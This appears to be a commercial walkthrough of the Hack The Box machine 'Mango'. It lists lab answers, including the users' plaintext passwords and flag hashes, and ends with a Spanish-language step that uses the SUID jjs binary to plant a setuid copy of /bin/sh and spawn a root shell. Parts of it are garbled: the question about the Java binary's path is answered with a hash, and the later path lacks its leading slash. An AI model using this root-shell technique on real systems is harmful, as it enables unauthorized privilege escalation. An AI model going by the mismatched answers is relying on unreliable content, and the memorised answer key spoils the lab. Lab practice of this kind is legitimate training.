# ⚡ SecLabs Playbook: Mango

![SecLabs](https://img.shields.io/badge/SecLabs-Offensive%20Playbook-0ea5e9?style=flat-square) ![Platform](https://img.shields.io/badge/Lab-Hack%20The%20Box-22c55e?style=flat-square) ![OS](https://img.shields.io/badge/OS-Linux-f97316?style=flat-square) ![Difficulty](https://img.shields.io/badge/Tier-Medium-8b5cf6?style=flat-square)

> **SecLabs Guides Field Runbook** — Step-by-step offensive playbook for **Mango** (Hack The Box). Full interactive certification tracks and enterprise runbooks are available on **[seclabs-guides.pages.dev](https://seclabs-guides.pages.dev)**.

---

## 0x01 · Lab Blueprint

| Field | Value |
| :--- | :--- |
| **Machine** | `Mango` |
| **Platform** | Hack The Box |
| **OS** | Linux |
| **Tier** | Medium |
| **CVE(s)** | N/A |
| **Initial Entry** | Public-Facing Network Service Exploitation |
| **Escalation Path** | Local Privilege Escalation |
| **Maintainer** | SecLabs Offensive Engineering |

---

## 0x02 · Kill-Chain Breakdown

| Stage | Phase | Focus |
| :---: | :--- | :--- |
| **01** | **Discovery** | Port scanning, daemon fingerprinting, and virtual-host/service mapping |
| **02** | **Enumeration** | Endpoint inspection, banner analysis, and credential/CVE discovery |
| **03** | **Foothold** | Public-Facing Network Service Exploitation |
| **04** | **Privilege Escalation** | Local Privilege Escalation |
| **05** | **Post-Exploitation** | Proof capture, lateral movement checks, and defensive validation |

---

## 0x03 · Execution Log & Evidence

![step_01.png](./images/step_01.png)

> **Assessment Query / Target Milestone:** How many open TCP ports are listening on Mango?

* **Observed Evidence / Output:** 3

![step_02.png](./images/step_02.png)

> **Assessment Query / Target Milestone:** What subdomain of the primary domain returns a different site on the HTTPS webserver?

* **Observed Evidence / Output:** staging-order.mango.htb

![step_03.png](./images/step_03.png)

> **Assessment Query / Target Milestone:** To what relative path is a user redirected on successfully logging into staging-order.mango.htb?

* **Observed Evidence / Output:** /home.php

![step_04.png](./images/step_04.png)

![step_05.png](./images/step_05.png)

**There are two users with accounts on staging-order.mango.htb. One is admin. What is the other?**

* **Observed Evidence / Output:** mango 

![step_06.png](./images/step_06.png)

![step_07.png](./images/step_07.png)

> **Assessment Query / Target Milestone:** What is the mango user's password on Mango?

* **Observed Evidence / Output:** h3mXK8RhU~f{]f5H

![step_08.png](./images/step_08.png)

> **Assessment Query / Target Milestone:** What is the admin user's password on Mango?

* **Observed Evidence / Output:** t9KcS3>!0B#2

![step_09.png](./images/step_09.png)

> **Assessment Query / Target Milestone:** Submit the flag located in the admin user's home directory.

* **Observed Evidence / Output:** 3d3b64dd387238a6a01a645c802879f8

![step_10.png](./images/step_10.png)

> **Assessment Query / Target Milestone:** What is the full path to the Java Binary with the SetUID Permission bit set?

* **Observed Evidence / Output:** 65b557318cd5232649d8e57515d0b5f5

![step_11.png](./images/step_11.png)

> 
> 
> 
> Tienes que entrar primero al intérprete:
> 
> ```bash
> usr/lib/jvm/java-11-openjdk-amd64/bin/jjs
> ```
> 
> Y cuando veas el prompt:
> 
> ```
> jjs>
> ```
> 
> Ahí sí pegas:
> 
> ```jsx
> Java.type('java.lang.Runtime').getRuntime().exec(['/bin/cp', '/bin/sh', '/tmp/sh']).waitFor();
> Java.type('java.lang.Runtime').getRuntime().exec(['/bin/chmod', 'u+s', '/tmp/sh']).waitFor();
> ```
> 
> Luego sales de `jjs` (`Ctrl+D`) y en tu bash normal:
> 
> ```bash
> /tmp/sh -p
> ```
>

---

## 0x04 · Hardening & Verification Matrix

| Vector | Remediation Control | Verification Command |
| :--- | :--- | :--- |
| **Public-Facing Network Service Exploitation** | Audit listening sockets via `ss -tulpn`, apply UFW / iptables rules, and patch daemon binaries. | `nmap -p- --open -T4 $TARGET_IP` |
| **Local Privilege Escalation** | Apply OS kernel security updates and implement centralized secret management. | `uname -r && apt-get -s upgrade | grep -i security` |

---

## 0x05 · MITRE ATT&CK Reference

| Tactic | Technique ID | Technique Name | Technical Application in Engagement |
| :--- | :--- | :--- | :--- |
| **Reconnaissance** | `T1595.002` | Active Scanning: Vulnerability Scanning | Automated and manual port scanning, banner grabbing, and service discovery |
| **Initial Access** | `T1190` | Exploit Public-Facing Application | Exploitation of exposed network/web service (Public-Facing Network Service Exploitation) |
| **Execution** | `T1059` | Command and Scripting Interpreter | Interactive reverse shell execution and remote command dispatch |
| **Privilege Escalation** | `T1068 / T1548` | Abuse Elevation Control Mechanism / Exploitation | Local elevation to administrative/root privileges (Local Privilege Escalation) |

---

### 🔐 Master Certification Runbooks (SecLabs Guides)

- 🌐 **Interactive Guides Portal:** [https://seclabs-guides.pages.dev](https://seclabs-guides.pages.dev)
- 🛒 **Instant License Store:** [https://seclabs-guides.myshoppex.io](https://seclabs-guides.myshoppex.io)
- 💬 **Telegram Support:** [@seclabs_support](https://t.me/seclabs_support)
